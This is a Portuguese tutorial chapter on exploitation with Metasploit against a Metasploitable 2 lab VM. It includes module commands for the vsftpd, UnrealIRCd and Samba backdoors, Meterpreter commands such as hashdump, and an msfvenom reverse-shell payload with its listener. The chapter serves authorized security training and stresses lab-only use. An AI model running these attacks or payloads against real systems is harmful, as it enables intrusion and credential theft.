# Exploração com Metasploit

Explorar é usar uma falha encontrada nas fases anteriores para conseguir acesso ao sistema. O Metasploit Framework junta exploits, payloads e ferramentas de pós-exploração num só lugar. É a ferramenta mais conhecida para essa fase.

> **Só no laboratório.** Um exploit executa código no alvo e pode derrubar o serviço. Use apenas máquinas suas (Metasploitable 2) ou com autorização por escrito e escopo definido.

## Os quatro conceitos

| Conceito | O que é |
| --- | --- |
| **Exploit** | O código que aproveita uma falha específica |
| **Payload** | O que roda no alvo depois que o exploit funciona (ex.: abrir um shell) |
| **Module** | Cada peça do Metasploit: exploits, scanners, pós-exploração |
| **Session** | O acesso que você ganhou no alvo, por onde dá para trabalhar |

## searchsploit: achar exploits offline

Antes do Metasploit, vale olhar a base **Exploit-DB**, que já vem no Kali. A partir da versão de um serviço (do capítulo de enumeração), procure falhas conhecidas:

```bash
searchsploit vsftpd 2.3.4
searchsploit -x unix/remote/17491.rb   # vê o código do exploit
searchsploit -m 17491                   # copia o exploit para a pasta atual
```

Nem todo exploit do Exploit-DB está no Metasploit, e vice-versa. Os dois se complementam.

## Abrindo o Metasploit

```bash
sudo systemctl start postgresql
sudo msfdb init        # cria o banco de dados, só na primeira vez
msfconsole
```

O banco guarda os resultados dos scans e facilita a busca. Dentro do console, o prompt vira `msf6 >`.

## Comandos básicos do console

| Comando | O que faz |
| --- | --- |
| `search vsftpd` | Procura módulos pelo nome |
| `use <caminho do módulo>` | Seleciona um módulo |
| `info` | Mostra o que o módulo faz e as opções |
| `show options` | Lista o que você precisa preencher |
| `set RHOSTS 192.168.56.101` | Define uma opção (aqui, o alvo) |
| `set LHOST 192.168.56.102` | Define o seu IP (para o alvo se conectar de volta) |
| `run` ou `exploit` | Executa |
| `sessions` | Lista os acessos abertos |
| `background` | Deixa a sessão de lado e volta ao console |
| `help` | Ajuda |

As opções em maiúsculas:

- **RHOSTS**: o alvo (remote host).
- **RPORT**: a porta do alvo.
- **LHOST**: o seu IP (local host), para onde o payload se conecta.
- **LPORT**: a sua porta de escuta.

## Primeiro exploit: passo a passo

O Metasploitable 2 tem o vsftpd 2.3.4, uma versão com uma falha famosa. No `msfconsole`:

```text
search vsftpd
use exploit/unix/ftp/vsftpd_234_backdoor
show options
set RHOSTS 192.168.56.101
run
```

Se der certo, aparece uma **sessão** com acesso ao alvo. Teste:

```text
whoami
id
```

Para sair da sessão sem fechá-la, use `background`; depois `sessions -i 1` para voltar.

## Payloads: bind e reverse

Depois que o exploit entra, o payload decide como você se conecta:

- **Reverse shell**: o alvo se conecta de volta a você. Passa melhor por firewalls. Precisa do `LHOST`.
- **Bind shell**: o alvo abre uma porta e espera você conectar. Mais simples, mas firewalls bloqueiam.

Na dúvida, use reverse.

## Meterpreter

O **Meterpreter** é um payload avançado do Metasploit. Em vez de um shell comum, ele dá um menu com comandos prontos, rodando só na memória do alvo. Comandos úteis:

```text
sysinfo       # dados do sistema
getuid        # com qual usuário você está
pwd  /  ls    # navegar
download arquivo    # baixar do alvo
upload arquivo      # enviar para o alvo
shell         # cai num shell comum do sistema
hashdump      # lista os hashes de senha (precisa de privilégio)
```

Para pegar um Meterpreter num exploit, escolha um payload desse tipo:

```text
set PAYLOAD linux/x86/meterpreter/reverse_tcp
set LHOST 192.168.56.102
```

## msfvenom: criar payloads

O `msfvenom` gera um payload como arquivo, para usar fora de um exploit (num teste de phishing autorizado, por exemplo).

```bash
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=192.168.56.102 LPORT=4444 -f elf -o payload.elf
msfvenom --list payloads | less
```

Para receber a conexão desse payload, use o módulo que fica só escutando:

```text
use exploit/multi/handler
set PAYLOAD linux/x86/meterpreter/reverse_tcp
set LHOST 192.168.56.102
set LPORT 4444
run
```

## Scanners do Metasploit

O Metasploit também tem módulos que só coletam informação, sem explorar. Úteis quando o nmap já achou a porta:

```text
use auxiliary/scanner/smb/smb_version
set RHOSTS 192.168.56.101
run
```

## Fluxo completo da fase

1. Pegue um serviço e versão da enumeração.
2. Procure um exploit: `search` no Metasploit e `searchsploit` na Exploit-DB.
3. Leia o que o módulo faz com `info`.
4. Preencha as opções com `show options` e `set`.
5. Escolha um payload (reverse, de preferência Meterpreter).
6. `run`. Se abrir sessão, confirme com `whoami`.
7. Anote: qual falha, qual módulo, que acesso conseguiu, prova.

## Prática no laboratório

Com o Metasploitable 2 na rede isolada, pratique três caminhos diferentes:

- **vsftpd 2.3.4** (porta 21): `exploit/unix/ftp/vsftpd_234_backdoor`.
- **UnrealIRCd** (porta 6667): `exploit/unix/irc/unreal_ircd_3281_backdoor`.
- **Samba** (porta 445): `exploit/multi/samba/usermap_script`.

Para cada um, siga o passo a passo, abra a sessão e rode `whoami`. Compare: alguns te dão acesso de **root** direto; outros, de um usuário comum, e aí entra o próximo capítulo (escalação de privilégios).

## Tarefas

- [ ] Pesquisei uma versão com o `searchsploit`
- [ ] Iniciei o banco e abri o `msfconsole`
- [ ] Explorei o vsftpd e abri uma sessão
- [ ] Rodei `whoami` na sessão
- [ ] Peguei um Meterpreter e usei `sysinfo`
- [ ] Explorei um segundo serviço (Samba ou UnrealIRCd)
